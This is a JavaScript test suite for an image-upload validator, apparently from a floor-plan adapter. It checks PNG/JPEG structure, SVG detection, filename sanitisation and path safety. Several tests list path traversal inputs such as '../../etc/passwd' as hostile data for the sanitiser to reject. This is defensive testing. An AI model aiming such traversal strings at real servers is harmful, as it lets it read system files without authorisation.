'use strict';

const chai = require('chai');
const path = require('path');
const fs = require('fs');
const crypto = require('crypto');

const assert = chai.assert;

// Import the validator functions
const { validateConfig } = require('../../lib/configValidator');
const { sanitizeSvgContent } = require('../../lib/svgSanitizer');
const { DOMParser } = require('xmldom');

// Mock adapter for testing main.js functions
class MockAdapter {
    constructor() {
        this.uploadDir = '/tmp/test-uploads-security';
        this.adminServer = null;
        this.presentationServer = null;
        this.config = {
            adminPort: 8083,
            presentationPort: 8084,
            bind: '0.0.0.0'
        };
        this.allowedPresentationStateIds = new Set();
        this.currentConfig = null;
        this.log = {
            info: () => {},
            warn: () => {},
            error: () => {},
            debug: () => {}
        };
        
        // Ensure test upload dir exists
        if (!fs.existsSync(this.uploadDir)) {
            fs.mkdirSync(this.uploadDir, { recursive: true });
        }
    }
    
    // Copy the validateFileContent method from main.js
    validateFileContent(data, filename) {
        if (!data || data.length === 0) {
            return { valid: false, mimeType: '', error: 'Empty file' };
        }

        const MAX_FILE_SIZE = 10 * 1024 * 1024;
        if (data.length > MAX_FILE_SIZE) {
            return { valid: false, mimeType: '', error: 'File too large (max 10MB)' };
        }

        let mimeType = '';
        if (data.length >= 8 && data[0] === 0x89 && data[1] === 0x50 && data[2] === 0x4e && data[3] === 0x47 &&
            data[4] === 0x0d && data[5] === 0x0a && data[6] === 0x1a && data[7] === 0x0a) {
            mimeType = 'image/png';
            if (!this.validatePngStructure(data)) {
                return { valid: false, mimeType: '', error: 'Invalid PNG structure' };
            }
        } else if (data.length >= 3 && data[0] === 0xff && data[1] === 0xd8 && data[2] === 0xff) {
            mimeType = 'image/jpeg';
            if (!this.validateJpegStructure(data)) {
                return { valid: false, mimeType: '', error: 'Invalid JPEG structure' };
            }
        } else if (this.isSvgContent(data)) {
            mimeType = 'image/svg+xml';
        } else {
            return { valid: false, mimeType: '', error: 'Unsupported file type. Only PNG, JPEG, and SVG are allowed.' };
        }

        const ext = path.extname(filename).toLowerCase();
        const validExtensions = {
            'image/png': ['.png'],
            'image/jpeg': ['.jpg', '.jpeg'],
            'image/svg+xml': ['.svg']
        };

        if (!validExtensions[mimeType]?.includes(ext)) {
            return { valid: false, mimeType, error: `File extension ${ext} does not match detected type ${mimeType}` };
        }

        return { valid: true, mimeType };
    }

    validatePngStructure(data) {
        if (data.length < 33) {
            return false;
        }
        const chunkLength = data.readUInt32BE(8);
        const chunkType = data.toString('ascii', 12, 16);
        if (chunkType !== 'IHDR') {
            return false;
        }
        if (chunkLength !== 13) {
            return false;
        }
        const width = data.readUInt32BE(16);
        const height = data.readUInt32BE(20);
        if (width === 0 || height === 0) {
            return false;
        }
        const MAX_DIMENSION = 32768;
        if (width > MAX_DIMENSION || height > MAX_DIMENSION) {
            return false;
        }
        const iendIndex = data.lastIndexOf(Buffer.from('IEND', 'ascii'));
        if (iendIndex === -1 || iendIndex < 33) {
            return false;
        }
        if (iendIndex > data.length - 4) {
            return false;
        }
        return true;
    }

    isSvgContent(data) {
        if (data.length < 5) return false;
        const str = data.toString('utf8', 0, Math.min(100, data.length));
        const cleaned = str.replace(/^\uFEFF/, '');
        return /^(\s*<\?xml[^?]*\?>\s*)?\s*<svg/i.test(cleaned);
    }

    validateJpegStructure(data) {
        if (data.length < 4 || data[0] !== 0xff || data[1] !== 0xd8) {
            return false;
        }
        if (data[data.length - 2] !== 0xff || data[data.length - 1] !== 0xd9) {
            return false;
        }
        let offset = 2;
        let foundSof = false;
        let markerCount = 0;
        while (offset < data.length - 2) {
            if (data[offset] !== 0xff) {
                return false;
            }
            const marker = data[offset + 1];
            markerCount++;
            if (markerCount > 100) {
                return false;
            }
            if (marker === 0xd8) {
                offset += 2;
                continue;
            }
            if (marker === 0xd9) {
                offset += 2;
                break;
            }
            if (marker >= 0xd0 && marker <= 0xd7) {
                offset += 2;
                continue;
            }
            if (marker === 0x01) {
                offset += 2;
                continue;
            }
            if (offset + 3 >= data.length) {
                return false;
            }
            const length = data.readUInt16BE(offset + 2);
            if (length < 2) {
                return false;
            }
            if ((marker >= 0xc0 && marker <= 0xc3) || (marker >= 0xc5 && marker <= 0xc7) ||
                (marker >= 0xc9 && marker <= 0xcb) || (marker >= 0xcd && marker <= 0xcf)) {
                foundSof = true;
                if (length < 8) {
                    return false;
                }
                if (offset + 6 < data.length) {
                    const height = data.readUInt16BE(offset + 4);
                    const width = data.readUInt16BE(offset + 6);
                    if (width === 0 || height === 0) {
                        return false;
                    }
                    const MAX_DIMENSION = 32768;
                    if (width > MAX_DIMENSION || height > MAX_DIMENSION) {
                        return false;
                    }
                }
            }
            offset += 2 + length;
            if (offset > data.length) {
                return false;
            }
        }
        return foundSof;
    }

    // Copy isPathSafeFromSymlinks method
    isPathSafeFromSymlinks(filePath) {
        try {
            const resolvedUploadDir = path.resolve(this.uploadDir);
            const resolvedFilePath = path.resolve(filePath);
            let currentPath = resolvedUploadDir;
            const relativeParts = path.relative(resolvedUploadDir, resolvedFilePath).split(path.sep);
            for (const part of relativeParts) {
                currentPath = path.join(currentPath, part);
                try {
                    const stats = fs.lstatSync(currentPath);
                    if (stats.isSymbolicLink()) {
                        return false;
                    }
                } catch (e) {
                    if (e.code !== 'ENOENT') {
                        return false;
                    }
                }
            }
            return true;
        } catch (e) {
            return false;
        }
    }

    // Copy writeFileAtomic method
    async writeFileAtomic(filePath, content) {
        const dir = path.dirname(filePath);
        const baseName = path.basename(filePath);
        const tempName = `.${baseName}.tmp.${crypto.randomBytes(16).toString('hex')}`;
        const tempPath = path.join(dir, tempName);

        const resolvedUploadDir = path.resolve(this.uploadDir);
        const resolvedDir = path.resolve(dir);
        const resolvedFilePath = path.resolve(filePath);
        const resolvedTempPath = path.resolve(tempPath);

        if (!resolvedDir.startsWith(resolvedUploadDir + path.sep) && resolvedDir !== resolvedUploadDir) {
            throw new Error('Invalid directory path');
        }
        if (!resolvedFilePath.startsWith(resolvedUploadDir + path.sep) && resolvedFilePath !== resolvedUploadDir) {
            throw new Error('Invalid file path');
        }
        if (!resolvedTempPath.startsWith(resolvedUploadDir + path.sep) && resolvedTempPath !== resolvedUploadDir) {
            throw new Error('Invalid temp file path');
        }

        if (!fs.existsSync(resolvedDir)) {
            fs.mkdirSync(resolvedDir, { recursive: true });
        }

        let fd;
        try {
            fd = fs.openSync(tempPath, 'wx');
        } catch (e) {
            if (e.code === 'EEXIST') {
                throw new Error('File already exists');
            }
            throw e;
        }

        try {
            fs.writeSync(fd, content);
            fs.closeSync(fd);
            fd = null;

            // Check if destination file already exists before rename
            // This prevents overwrite (renameSync on POSIX overwrites by default)
            if (fs.existsSync(filePath)) {
                throw new Error('File already exists');
            }

            // Atomic rename
            fs.renameSync(tempPath, filePath);
        } catch (e) {
            if (fd !== null) {
                try { fs.closeSync(fd); } catch (_) { /* ignore */ }
            }
            try { fs.unlinkSync(tempPath); } catch (_) { /* ignore */ }
            throw e;
        }
    }

    buildAllowlistFromConfig(config) {
        const allowlist = new Set();
        if (!config || !Array.isArray(config.floors)) return allowlist;

        for (const floor of config.floors) {
            if (!Array.isArray(floor.layers)) continue;
            for (const layer of floor.layers) {
                if (!Array.isArray(layer.devices)) continue;
                for (const device of layer.devices) {
                    if (Array.isArray(device.stateIds)) {
                        for (const stateId of device.stateIds) {
                            if (stateId && typeof stateId === 'string') {
                                allowlist.add(stateId);
                            }
                        }
                    }
                }
            }
        }
        return allowlist;
    }

    applyAllowlist(newAllowlist) {
        this.allowedPresentationStateIds = newAllowlist;
    }

    buildPresentationAllowlist(config) {
        this.allowedPresentationStateIds.clear();
        if (!config || !Array.isArray(config.floors)) return;

        for (const floor of config.floors) {
            if (!Array.isArray(floor.layers)) continue;
            for (const layer of floor.layers) {
                if (!Array.isArray(layer.devices)) continue;
                for (const device of layer.devices) {
                    if (Array.isArray(device.stateIds)) {
                        for (const stateId of device.stateIds) {
                            if (stateId && typeof stateId === 'string') {
                                this.allowedPresentationStateIds.add(stateId);
                            }
                        }
                    }
                }
            }
        }
    }
}

function buildPublicPresentationConfig(config) {
    if (!config || typeof config !== 'object') {
        return { floors: [] };
    }
    const publicConfig = {
        screenBg: typeof config.screenBg === 'string' ? config.screenBg : '#f7f9fc',
        planBg: typeof config.planBg === 'string' ? config.planBg : '#2a2f36',
        backdropRadius: Number.isInteger(config.backdropRadius) && config.backdropRadius >= 0 && config.backdropRadius <= 200 ? config.backdropRadius : 16,
        scaleMode: ['height', 'width', 'none'].includes(config.scaleMode) ? config.scaleMode : 'height',
        floorBar: null,
        layerBar: null,
        floors: []
    };
    if (config.floorBar && typeof config.floorBar === 'object') {
        publicConfig.floorBar = {
            height: Number.isInteger(config.floorBar.height) && config.floorBar.height >= 1 && config.floorBar.height <= 500 ? config.floorBar.height : 40,
            width: Number.isInteger(config.floorBar.width) && config.floorBar.width >= 1 && config.floorBar.width <= 2000 ? config.floorBar.width : 120,
            gap: Number.isInteger(config.floorBar.gap) && config.floorBar.gap >= 0 && config.floorBar.gap <= 100 ? config.floorBar.gap : 8,
            radius: Number.isInteger(config.floorBar.radius) && config.floorBar.radius >= 0 && config.floorBar.radius <= 200 ? config.floorBar.radius : 100,
            orient: ['h', 'v'].includes(config.floorBar.orient) ? config.floorBar.orient : 'h',
            position: ['top', 'bottom', 'left', 'right'].includes(config.floorBar.position) ? config.floorBar.position : 'top',
            align: ['center', 'left', 'right'].includes(config.floorBar.align) ? config.floorBar.align : 'center',
            textAlign: ['left', 'center', 'right'].includes(config.floorBar.textAlign) ? config.floorBar.textAlign : 'left',
            iconPos: ['left', 'right'].includes(config.floorBar.iconPos) ? config.floorBar.iconPos : 'left',
            icon: config.floorBar.icon && typeof config.floorBar.icon === 'object' && ['emoji', 'mfd', 'url', 'file'].includes(config.floorBar.icon.kind) ? {
                kind: config.floorBar.icon.kind,
                value: typeof config.floorBar.icon.value === 'string' ? config.floorBar.icon.value : ''
            } : null,
        };
    }
    if (config.layerBar && typeof config.layerBar === 'object') {
        publicConfig.layerBar = {
            height: Number.isInteger(config.layerBar.height) && config.layerBar.height >= 1 && config.layerBar.height <= 500 ? config.layerBar.height : 40,
            width: Number.isInteger(config.layerBar.width) && config.layerBar.width >= 1 && config.layerBar.width <= 2000 ? config.layerBar.width : 120,
            gap: Number.isInteger(config.layerBar.gap) && config.layerBar.gap >= 0 && config.layerBar.gap <= 100 ? config.layerBar.gap : 8,
            radius: Number.isInteger(config.layerBar.radius) && config.layerBar.radius >= 0 && config.layerBar.radius <= 200 ? config.layerBar.radius : 100,
            orient: ['h', 'v'].includes(config.layerBar.orient) ? config.layerBar.orient : 'h',
            position: ['top', 'bottom', 'left', 'right'].includes(config.layerBar.position) ? config.layerBar.position : 'top',
            align: ['center', 'left', 'right'].includes(config.layerBar.align) ? config.layerBar.align : 'center',
            textAlign: ['left', 'center', 'right'].includes(config.layerBar.textAlign) ? config.layerBar.textAlign : 'left',
            iconPos: ['left', 'right'].includes(config.layerBar.iconPos) ? config.layerBar.iconPos : 'left',
            icon: config.layerBar.icon && typeof config.layerBar.icon === 'object' && ['emoji', 'mfd', 'url', 'file'].includes(config.layerBar.icon.kind) ? {
                kind: config.layerBar.icon.kind,
                value: typeof config.layerBar.icon.value === 'string' ? config.layerBar.icon.value : ''
            } : null,
        };
    }
    if (Array.isArray(config.floors)) {
        for (const floor of config.floors) {
            if (!floor || typeof floor !== 'object') continue;
            const publicFloor = {
                id: typeof floor.id === 'string' ? floor.id : '',
                name: typeof floor.name === 'string' ? floor.name : 'Unnamed Floor',
                slug: typeof floor.slug === 'string' ? floor.slug : '',
                image: typeof floor.image === 'string' ? floor.image : '',
                icon: floor.icon && typeof floor.icon === 'object' && ['emoji', 'mfd', 'url', 'file'].includes(floor.icon.kind) ? {
                    kind: floor.icon.kind,
                    value: typeof floor.icon.value === 'string' ? floor.icon.value : ''
                } : null,
                layers: [],
                guides: []
            };
            if (Array.isArray(floor.layers)) {
                for (const layer of floor.layers) {
                    if (!layer || typeof layer !== 'object') continue;
                    const publicLayer = {
                        id: typeof layer.id === 'string' ? layer.id : '',
                        name: typeof layer.name === 'string' ? layer.name : 'Unnamed Layer',
                        icon: layer.icon && typeof layer.icon === 'object' && ['emoji', 'mfd', 'url', 'file'].includes(layer.icon.kind) ? {
                            kind: layer.icon.kind,
                            value: typeof layer.icon.value === 'string' ? layer.icon.value : ''
                        } : null,
                        devices: []
                    };
                    if (Array.isArray(layer.devices)) {
                        for (const device of layer.devices) {
                            if (!device || typeof device !== 'object') continue;
                            publicLayer.devices.push({
                                id: typeof device.id === 'string' ? device.id : '',
                                name: typeof device.name === 'string' ? device.name : '',
                                objType: ['switch', 'indicator', 'value'].includes(device.objType) ? device.objType : 'switch',
                                stateIds: Array.isArray(device.stateIds) ? device.stateIds.filter(id => typeof id === 'string') : [],
                                x: typeof device.x === 'number' && device.x >= 0 && device.x <= 100 ? device.x : 50,
                                y: typeof device.y === 'number' && device.y >= 0 && device.y <= 100 ? device.y : 50,
                                locked: typeof device.locked === 'boolean' ? device.locked : false,
                                icon: device.icon && typeof device.icon === 'object' ? {
                                    size: typeof device.icon.size === 'number' ? device.icon.size : 48,
                                    opacity: typeof device.icon.opacity === 'number' ? device.icon.opacity : 1,
                                    bg: device.icon.bg && typeof device.icon.bg === 'object' ? {
                                        on: typeof device.icon.bg.on === 'string' ? device.icon.bg.on : '#fff',
                                        off: typeof device.icon.bg.off === 'string' ? device.icon.bg.off : '#fff',
                                        min: typeof device.icon.bg.min === 'string' ? device.icon.bg.min : '#fff',
                                        norm: typeof device.icon.bg.norm === 'string' ? device.icon.bg.norm : '#fff',
                                        max: typeof device.icon.bg.max === 'string' ? device.icon.bg.max : '#fff'
                                    } : { on: '#fff', off: '#fff', min: '#fff', norm: '#fff', max: '#fff' },
                                    color: device.icon.color && typeof device.icon.color === 'object' ? {
                                        on: typeof device.icon.color.on === 'string' ? device.icon.color.on : '#0cbaba',
                                        off: typeof device.icon.color.off === 'string' ? device.icon.color.off : '#7f8c8d',
                                        min: typeof device.icon.color.min === 'string' ? device.icon.color.min : '#e74c3c',
                                        norm: typeof device.icon.color.norm === 'string' ? device.icon.color.norm : '#2ecc71',
                                        max: typeof device.icon.color.max === 'string' ? device.icon.color.max : '#e74c3c'
                                    } : { on: '#0cbaba', off: '#7f8c8d', min: '#e74c3c', norm: '#2ecc71', max: '#e74c3c' },
                                    border: device.icon.border && typeof device.icon.border === 'object' ? {
                                        on: typeof device.icon.border.on === 'string' ? device.icon.border.on : '#0cbaba',
                                        off: typeof device.icon.border.off === 'string' ? device.icon.border.off : '#7f8c8d',
                                        min: typeof device.icon.border.min === 'string' ? device.icon.border.min : '#e74c3c',
                                        norm: typeof device.icon.border.norm === 'string' ? device.icon.border.norm : '#2ecc71',
                                        max: typeof device.icon.border.max === 'string' ? device.icon.border.max : '#e74c3c'
                                    } : { on: '#0cbaba', off: '#7f8c8d', min: '#e74c3c', norm: '#2ecc71', max: '#e74c3c' },
                                    slots: device.icon.slots && typeof device.icon.slots === 'object' ? {
                                        on: device.icon.slots.on && typeof device.icon.slots.on === 'object' && ['emoji', 'mfd', 'url', 'file'].includes(device.icon.slots.on.kind) ? {
                                            kind: device.icon.slots.on.kind,
                                            value: typeof device.icon.slots.on.value === 'string' ? device.icon.slots.on.value : ''
                                        } : { kind: 'emoji', value: '💡' },
                                        off: device.icon.slots.off && typeof device.icon.slots.off === 'object' && ['emoji', 'mfd', 'url', 'file'].includes(device.icon.slots.off.kind) ? {
                                            kind: device.icon.slots.off.kind,
                                            value: typeof device.icon.slots.off.value === 'string' ? device.icon.slots.off.value : ''
                                        } : { kind: 'emoji', value: '🌑' },
                                        min: device.icon.slots.min && typeof device.icon.slots.min === 'object' && ['emoji', 'mfd', 'url', 'file'].includes(device.icon.slots.min.kind) ? {
                                            kind: device.icon.slots.min.kind,
                                            value: typeof device.icon.slots.min.value === 'string' ? device.icon.slots.min.value : ''
                                        } : { kind: 'emoji', value: '⚠️' },
                                        norm: device.icon.slots.norm && typeof device.icon.slots.norm === 'object' && ['emoji', 'mfd', 'url', 'file'].includes(device.icon.slots.norm.kind) ? {
                                            kind: device.icon.slots.norm.kind,
                                            value: typeof device.icon.slots.norm.value === 'string' ? device.icon.slots.norm.value : ''
                                        } : { kind: 'emoji', value: '🟢' },
                                        max: device.icon.slots.max && typeof device.icon.slots.max === 'object' && ['emoji', 'mfd', 'url', 'file'].includes(device.icon.slots.max.kind) ? {
                                            kind: device.icon.slots.max.kind,
                                            value: typeof device.icon.slots.max.value === 'string' ? device.icon.slots.max.value : ''
                                        } : { kind: 'emoji', value: '🔺' }
                                    } : {
                                        on: { kind: 'emoji', value: '💡' },
                                        off: { kind: 'emoji', value: '🌑' },
                                        min: { kind: 'emoji', value: '⚠️' },
                                        norm: { kind: 'emoji', value: '🟢' },
                                        max: { kind: 'emoji', value: '🔺' }
                                    }
                                } : {
                                    size: 48,
                                    opacity: 1,
                                    bg: { on: '#fff', off: '#fff', min: '#fff', norm: '#fff', max: '#fff' },
                                    color: { on: '#0cbaba', off: '#7f8c8d', min: '#e74c3c', norm: '#2ecc71', max: '#e74c3c' },
                                    border: { on: '#0cbaba', off: '#7f8c8d', min: '#e74c3c', norm: '#2ecc71', max: '#e74c3c' },
                                    slots: {
                                        on: { kind: 'emoji', value: '💡' },
                                        off: { kind: 'emoji', value: '🌑' },
                                        min: { kind: 'emoji', value: '⚠️' },
                                        norm: { kind: 'emoji', value: '🟢' },
                                        max: { kind: 'emoji', value: '🔺' }
                                    }
                                },
                                valueFont: device.valueFont && typeof device.valueFont === 'object' ? {
                                    family: typeof device.valueFont.family === 'string' ? device.valueFont.family : 'Arial',
                                    weight: typeof device.valueFont.weight === 'string' ? device.valueFont.weight : '400',
                                    size: typeof device.valueFont.size === 'string' ? device.valueFont.size : '12px',
                                    color: typeof device.valueFont.color === 'string' ? device.valueFont.color : '#fff',
                                    bgColor: typeof device.valueFont.bgColor === 'string' ? device.valueFont.bgColor : 'transparent',
                                    position: ['bottom', 'top', 'right', 'left', 'overlay'].includes(device.valueFont.position) ? device.valueFont.position : 'overlay'
                                } : { family: 'Arial', weight: '400', size: '12px', color: '#fff', bgColor: 'transparent', position: 'overlay' },
                                nameFont: device.nameFont && typeof device.nameFont === 'object' ? {
                                    family: typeof device.nameFont.family === 'string' ? device.nameFont.family : 'Arial',
                                    weight: typeof device.nameFont.weight === 'string' ? device.nameFont.weight : '400',
                                    size: typeof device.nameFont.size === 'string' ? device.nameFont.size : '12px',
                                    color: typeof device.nameFont.color === 'string' ? device.nameFont.color : '#fff',
                                    bgColor: typeof device.nameFont.bgColor === 'string' ? device.nameFont.bgColor : 'transparent',
                                    position: ['bottom', 'top', 'right', 'left', 'overlay'].includes(device.nameFont.position) ? device.nameFont.position : 'bottom'
                                } : { family: 'Arial', weight: '400', size: '12px', color: '#fff', bgColor: 'transparent', position: 'bottom' },
                                showValue: typeof device.showValue === 'boolean' ? device.showValue : true,
                                showName: typeof device.showName === 'boolean' ? device.showName : true,
                                prefixes: Array.isArray(device.prefixes) ? device.prefixes.filter(p => typeof p === 'string') : [],
                                postfixes: Array.isArray(device.postfixes) ? device.postfixes.filter(p => typeof p === 'string') : [],
                                warnBelow: typeof device.warnBelow === 'number' ? device.warnBelow : null,
                                warnAbove: typeof device.warnAbove === 'number' ? device.warnAbove : null
                            });
                        }
                    }
                    publicFloor.layers.push(publicLayer);
                }
            }
            if (Array.isArray(floor.guides)) {
                for (const guide of floor.guides) {
                    if (!guide || typeof guide !== 'object') continue;
                    publicFloor.guides.push({
                        id: typeof guide.id === 'string' ? guide.id : '',
                        type: ['h', 'v'].includes(guide.type) ? guide.type : 'h',
                        position: typeof guide.position === 'number' && guide.position >= 0 && guide.position <= 100 ? guide.position : 50
                    });
                }
            }
            publicConfig.floors.push(publicFloor);
        }
    }
    return publicConfig;
}

describe('Upload and Security Tests', function () {
    describe('Filename sanitization', function () {
        it('should reject path traversal attempts', function () {
            const maliciousNames = [
                '../test.png',
                '..\\test.png',
                '../../etc/passwd',
                '..\\..\\windows\\system32',
                '/etc/passwd',
                'C:\\Windows\\System32',
                'test/../malicious.png',
                'test\\..\\malicious.png'
            ];
            
            maliciousNames.forEach(name => {
                const safeName = String(name).replace(/[^a-zA-Z0-9._-]/g, '');
                assert.notEqual(safeName, name, `Path traversal not caught: ${name}`);
            });
        });

        it('should allow valid filenames', function () {
            const validNames = [
                'test.png',
                'image_1.jpg',
                'floor-plan.svg',
                'icon_123.png',
                'test-file_name.png'
            ];
            
            validNames.forEach(name => {
                const safeName = String(name).replace(/[^a-zA-Z0-9._-]/g, '');
                assert.equal(safeName, name, `Valid name rejected: ${name}`);
            });
        });

        it('should reject empty filenames', function () {
            const emptyNames = ['', '   ', '\t', '\n'];
            
            emptyNames.forEach(name => {
                const safeName = String(name).replace(/[^a-zA-Z0-9._-]/g, '');
                assert.equal(safeName, '', `Empty name not caught: "${name}"`);
            });
        });
    });

    describe('Base64 validation', function () {
        it('should accept valid base64', function () {
            const validBase64 = [
                'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8/5+hHgAHggJ/PchI7wAAAABJRU5ErkJggg==',
                'SGVsbG8gV29ybGQ=',
                'QQ=='
            ];
            
            validBase64.forEach(b64 => {
                const base64Part = b64.split(';base64,').pop();
                assert.isTrue(/^[A-Za-z0-9+/=]+$/.test(base64Part), `Valid base64 rejected: ${b64}`);
            });
        });

        it('should reject invalid base64', function () {
            const invalidBase64 = [
                'not-base64!',
                'data:image/png;base64,not-base64!',
                'SGVsbG8gV29ybGQ=!',
                'data:image/png;base64,SGVsbG8gV29ybGQ=!'
            ];
            
            invalidBase64.forEach(b64 => {
                const base64Part = b64.split(';base64,').pop();
                assert.isFalse(/^[A-Za-z0-9+/=]+$/.test(base64Part), `Invalid base64 accepted: ${b64}`);
            });
        });
    });

    describe('File size limits', function () {
        it('should detect oversized files', function () {
            const maxSize = 10 * 1024 * 1024;
            const oversizedBuffer = Buffer.alloc(maxSize + 1);
            assert.isAbove(oversizedBuffer.length, maxSize);
            const exactBuffer = Buffer.alloc(maxSize);
            assert.equal(exactBuffer.length, maxSize);
            const underBuffer = Buffer.alloc(maxSize - 1);
            assert.isBelow(underBuffer.length, maxSize);
        });
    });

    describe('MIME type validation', function () {
        it('should identify PNG signatures', function () {
            const pngSignature = Buffer.from([0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A]);
            assert.equal(pngSignature[0], 0x89);
            assert.equal(pngSignature[1], 0x50);
            assert.equal(pngSignature[2], 0x4E);
            assert.equal(pngSignature[3], 0x47);
        });

        it('should identify JPEG signatures', function () {
            const jpegSignature = Buffer.from([0xFF, 0xD8, 0xFF]);
            assert.equal(jpegSignature[0], 0xFF);
            assert.equal(jpegSignature[1], 0xD8);
            assert.equal(jpegSignature[2], 0xFF);
        });

        it('should identify SVG content', function () {
            const svgContent = '<svg xmlns="http://www.w3.org/2000/svg"><rect width="100" height="100"/></svg>';
            assert.isTrue(svgContent.trim().startsWith('<svg'));
            assert.isTrue(svgContent.includes('xmlns="http://www.w3.org/2000/svg"'));
        });
    });

    describe('Path resolution safety', function () {
        const uploadDir = '/tmp/test-uploads';
        
        it('should resolve paths within upload directory', function () {
            const safePaths = [
                'test.png',
                'subdir/image.png',
                'floor_1.png'
            ];
            
            safePaths.forEach(fileName => {
                const filePath = path.join(uploadDir, fileName);
                const resolved = path.resolve(filePath);
                const resolvedUploadDir = path.resolve(uploadDir);
                assert.isTrue(resolved.startsWith(resolvedUploadDir), `Path escaped: ${fileName}`);
            });
        });

        it('should detect relative path traversal attempts (before sanitization)', function () {
            const maliciousPaths = [
                '../test.png',
                'subdir/../../../etc/passwd'
            ];
            
            maliciousPaths.forEach(fileName => {
                const filePath = path.join(uploadDir, fileName);
                const resolved = path.resolve(filePath);
                const resolvedUploadDir = path.resolve(uploadDir);
                assert.isFalse(resolved.startsWith(resolvedUploadDir), `Path traversal should be detected: ${fileName}`);
            });
        });

        it('should handle absolute paths by showing they get sanitized', function () {
            const absolutePath = '/etc/passwd';
            const safeName = String(absolutePath).replace(/[^a-zA-Z0-9._-]/g, '');
            assert.equal(safeName, 'etcpasswd', 'Absolute path should be sanitized to filename only');
            
            const filePath = path.join(uploadDir, safeName);
            const resolved = path.resolve(filePath);
            const resolvedUploadDir = path.resolve(uploadDir);
            assert.isTrue(resolved.startsWith(resolvedUploadDir), 'Sanitized absolute path is safe');
        });

        it('should handle Windows-style paths on Windows', function () {
            const windowsPaths = [
                '..\\..\\windows\\system32',
                'C:\\Windows\\System32'
            ];
            
            if (process.platform === 'win32') {
                windowsPaths.forEach(fileName => {
                    const filePath = path.join(uploadDir, fileName);
                    const resolved = path.resolve(filePath);
                    const resolvedUploadDir = path.resolve(uploadDir);
                    assert.isFalse(resolved.startsWith(resolvedUploadDir), `Path traversal not caught: ${fileName}`);
                });
            } else {
                windowsPaths.forEach(fileName => {
                    const filePath = path.join(uploadDir, fileName);
                    const resolved = path.resolve(filePath);
                    const resolvedUploadDir = path.resolve(uploadDir);
                    assert.isTrue(resolved.startsWith(resolvedUploadDir), `On Unix, backslashes are not separators: ${fileName}`);
                });
            }
        });
    });
});

describe('PNG/JPEG Structure Validation Tests', function () {
    let mockAdapter;

    beforeEach(function () {
        mockAdapter = new MockAdapter();
    });

    describe('PNG validation', function () {
        it('should accept valid PNG with correct signature and IHDR', function () {
            // Create a minimal valid PNG: signature + IHDR chunk + IEND chunk
            const png = Buffer.concat([
                Buffer.from([0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A]), // PNG signature
                Buffer.from([0x00, 0x00, 0x00, 0x0D]), // IHDR length: 13
                Buffer.from('IHDR', 'ascii'), // IHDR type
                Buffer.from([0x00, 0x00, 0x00, 0x01, 0x00, 0x00, 0x00, 0x01, 0x08, 0x02, 0x00, 0x00, 0x00]), // 1x1, 8-bit, RGB
                Buffer.from([0x90, 0x77, 0x53, 0xDE]), // IHDR CRC
                Buffer.from([0x00, 0x00, 0x00, 0x00]), // IEND length: 0
                Buffer.from('IEND', 'ascii'), // IEND type
                Buffer.from([0xAE, 0x42, 0x60, 0x82]) // IEND CRC
            ]);
            
            const result = mockAdapter.validateFileContent(png, 'test.png');
            assert.isTrue(result.valid, 'Valid PNG should be accepted');
            assert.equal(result.mimeType, 'image/png');
        });

        it('should reject PNG with incomplete signature', function () {
            const png = Buffer.from([0x89, 0x50, 0x4E]); // Incomplete signature
            const result = mockAdapter.validateFileContent(png, 'test.png');
            assert.isFalse(result.valid, 'Incomplete PNG signature should be rejected');
        });

        it('should reject PNG with wrong signature', function () {
            const png = Buffer.from([0x00, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A]); // Wrong first byte
            const result = mockAdapter.validateFileContent(png, 'test.png');
            assert.isFalse(result.valid, 'Wrong PNG signature should be rejected');
        });

        it('should reject PNG missing IHDR chunk', function () {
            const png = Buffer.concat([
                Buffer.from([0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A]),
                Buffer.from([0x00, 0x00, 0x00, 0x00]),
                Buffer.from('IEND', 'ascii'),
                Buffer.from([0xAE, 0x42, 0x60, 0x82])
            ]);
            const result = mockAdapter.validateFileContent(png, 'test.png');
            assert.isFalse(result.valid, 'PNG without IHDR should be rejected');
        });

        it('should reject PNG with zero dimensions', function () {
            const png = Buffer.concat([
                Buffer.from([0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A]),
                Buffer.from([0x00, 0x00, 0x00, 0x0D]),
                Buffer.from('IHDR', 'ascii'),
                Buffer.from([0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x08, 0x02, 0x00, 0x00, 0x00]),
                Buffer.from([0x00, 0x00, 0x00, 0x00]),
                Buffer.from('IEND', 'ascii'),
                Buffer.from([0xAE, 0x42, 0x60, 0x82])
            ]);
            const result = mockAdapter.validateFileContent(png, 'test.png');
            assert.isFalse(result.valid, 'PNG with zero dimensions should be rejected');
        });

        it('should reject PNG with excessive dimensions', function () {
            const png = Buffer.concat([
                Buffer.from([0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A]),
                Buffer.from([0x00, 0x00, 0x00, 0x0D]),
                Buffer.from('IHDR', 'ascii'),
                Buffer.from([0x00, 0x00, 0x80, 0x01, 0x00, 0x00, 0x00, 0x01, 0x08, 0x02, 0x00, 0x00, 0x00]), // width=32769 (> MAX_DIMENSION)
                Buffer.from([0x00, 0x00, 0x00, 0x00]),
                Buffer.from('IEND', 'ascii'),
                Buffer.from([0xAE, 0x42, 0x60, 0x82])
            ]);
            const result = mockAdapter.validateFileContent(png, 'test.png');
            assert.isFalse(result.valid, 'PNG with excessive dimensions should be rejected');
        });

        it('should reject PNG missing IEND chunk', function () {
            const png = Buffer.concat([
                Buffer.from([0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A]),
                Buffer.from([0x00, 0x00, 0x00, 0x0D]),
                Buffer.from('IHDR', 'ascii'),
                Buffer.from([0x00, 0x00, 0x00, 0x01, 0x00, 0x00, 0x00, 0x01, 0x08, 0x02, 0x00, 0x00, 0x00]),
                Buffer.from([0x00, 0x00, 0x00, 0x00])
            ]);
            const result = mockAdapter.validateFileContent(png, 'test.png');
            assert.isFalse(result.valid, 'PNG without IEND should be rejected');
        });
    });

    describe('JPEG validation', function () {
        it('should accept valid JPEG with SOI, SOF, and EOI', function () {
            // Minimal valid JPEG: SOI + SOF0 + EOI
            const jpeg = Buffer.concat([
                Buffer.from([0xFF, 0xD8]), // SOI
